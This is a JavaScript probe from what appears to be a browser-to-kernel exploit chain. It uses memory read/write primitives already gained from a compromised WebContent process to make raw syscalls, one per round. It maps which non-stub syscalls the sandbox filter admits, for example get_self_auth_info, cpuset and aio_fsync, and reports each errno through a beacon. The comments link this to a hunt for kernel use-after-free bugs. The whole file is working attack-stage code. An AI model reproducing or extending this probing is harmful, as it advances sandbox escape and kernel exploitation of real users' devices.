// probe552 — non-stub filter map (safe oracle).
//
// probe551 proved the WebContent filter is broader than the 326 libkernel_web
// export stubs: it reached getresuid/getresgid (360/361) and the setgid family
// (181/311/312). This probe asks the same question for the eight non-stub
// numbers that appear as roots of the full-735-sysent `free+unlock` scan
// (research/subagent_full_sysent_reachability.md).
//
// One syscall per round, so a panic (if any) loses only that round. The static
// read (research/subagent_nonstub_filter_handlers.md) is the authority on the
// exact gates; these arguments are chosen to hit the first gate/error path:
//
//   0 control  getresuid(360)            known allowed (probe551 = 0)
//   1 607 get_self_auth_info(path,out)    copyinstr path; nonexistent -> ENOENT
//   2 484 cpuset(-1)                      bit62 gate first
//   3 709 streamwrite(0,0,0x10,buf)       app gate first; len/buf valid
//   4 568 budget_create(1,0,0,0,0)        bit62 gate first
//   5 704 apr_ctrl(0,0,0,0,0)             bit62 gate first; cmd 0 invalid
//   6 722 workspace_ctrl(0,0,0,0,0)       devkit gate first; cmd 0 invalid
//   7 465 aio_fsync(0x80,aiocb)           cap_check(0x2ab) first
//   8 359 aio_waitcomplete(&aiocb,0)      cap_check(0x2ab) first
//
// Expected mapping (verified by research/subagent_nonstub_filter_handlers.md):
//   607 ENOENT 2 / EINVAL 0x16  => filter allowed (namei/type check)
//   484 ENOSYS 0x4e             => filter allowed (bit-62 gate)
//   709 ENOENT 2 / EINVAL 0x16 / ENOSYS 0x4e => filter allowed (appmgr gate)
//   568 ENOSYS 0x4e             => filter allowed (bit-62 gate)
//   704/722/465/359 EPERM 1     => the handler's own gate; the number was
//                                  admitted, but a filter denial also returns
//                                  EPERM, so this is ambiguous from the return
//                                  value alone.
// A valid fd/positive is a real surface.
const P552_SYS = {
  getresuid: 0x168,
  get_self_auth_info: 0x25f,
  cpuset: 0x1e4,
  streamwrite: 0x2c5,
  budget_create: 0x238,
  apr_ctrl: 0x2c0,
  workspace_ctrl: 0x2d2,
  aio_fsync: 0x1d1,
  aio_waitcomplete: 0x167,
};

const P552_TAG = [
  'ctl_getresuid',
  'get_self_auth_info',
  'cpuset',
  'streamwrite',
  'budget_create',
  'apr_ctrl',
  'workspace_ctrl',
  'aio_fsync',
  'aio_waitcomplete',
];

let p552_out = 0;
let p552_path = 0;
let p552_aiocb = 0;
let p552_aiocbptr = 0;
let p552_buf = 0;

function p552_zero(addr, n) {
  for (let i = 0; i < n; i++) write8(addr + i, 0);
}

function p552_str(addr, s) {
  for (let i = 0; i < s.length; i++) write8(addr + i, s.charCodeAt(i));
  write8(addr + s.length, 0);
}

function poc_prepare() {
  p552_out = malloc(0x100);
  p552_path = malloc(0x40);
  p552_aiocb = malloc(0x100);
  p552_aiocbptr = malloc(8);
  p552_buf = malloc(0x40);
  p552_zero(p552_out, 0x100);
  p552_zero(p552_aiocb, 0x100);
  p552_zero(p552_buf, 0x40);
  write64(p552_aiocbptr, 0n);
  p552_str(p552_path, '/nonexistent_552');
  // boot.js reads POC_ROUNDS before poc_prepare(); index.html is authoritative.
  globalThis.POC_ROUNDS = 9;
}

function poc_run() {
  const t = native_context.targets;
  const R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const S = (id, args, tag) => ({ rax: id, address: t.syscall_wrapper, args, tag });

  if (R === 0) return [S(P552_SYS.getresuid, [p552_out, p552_out + 4, p552_out + 8], 'ctl'), ER];
  if (R === 1) return [S(P552_SYS.get_self_auth_info, [p552_path, p552_out], 'authinfo'), ER];
  if (R === 2) return [S(P552_SYS.cpuset, [-1], 'cpuset'), ER];
  if (R === 3) return [S(P552_SYS.streamwrite, [0, 0, 0x10, p552_buf], 'streamwrite'), ER];
  if (R === 4) return [S(P552_SYS.budget_create, [1, 0, 0, 0, 0], 'budget_create'), ER];
  if (R === 5) return [S(P552_SYS.apr_ctrl, [0, 0, 0, 0, 0], 'apr_ctrl'), ER];
  if (R === 6) return [S(P552_SYS.workspace_ctrl, [0, 0, 0, 0, 0], 'workspace_ctrl'), ER];
  if (R === 7) return [S(P552_SYS.aio_fsync, [0x80, p552_aiocb], 'aio_fsync'), ER];
  if (R === 8) return [S(P552_SYS.aio_waitcomplete, [p552_aiocbptr, 0], 'aio_waitcomplete'), ER];
  return [ER];
}

function p552_num(x) {
  if (x === null || x === undefined) return -2;
  return Number(BigInt.asIntN(64, x));
}

function p552_errno(x) {
  try {
    const p = BigInt.asUintN(64, x);
    if (p < 0x800000000n || p >= 0x900000000n) return -1;
    return read_uint32(read_memory(Number(p), 4, 'p552e'), 0);
  } catch (e) {
    return -1;
  }
}

function p552_admit(R, er) {
  if (R === 0) return 'ctl';
  // A non-EPERM errno proves the handler ran, i.e. the filter admitted the number.
  if (R === 1) return er === 1 ? 'amb' : 'yes';
  if (R === 2 || R === 4) return er === 0x4e ? 'yes' : 'amb';
  if (R === 3) return er === 1 ? 'amb' : 'yes';
  return 'amb'; // 704/722/465/359: handler's own EPERM, indistinguishable
}

function poc_done() {
  const v = globalThis.POC_PREV;
  const R = globalThis.POC_ROUND;
  const tag = P552_TAG[R] || '?';
  // v[0] = auto getpid, v[1] = the round's syscall, last = errno marker.
  const ret = p552_num(v[1]);
  const er = p552_errno(v[v.length - 1]);
  beacon('P552', `R=${R}|tag=${tag}|ret=${ret}|errno=${er}|admit=${p552_admit(R, er)}`);
  return false;
}

function poc_finish() {}
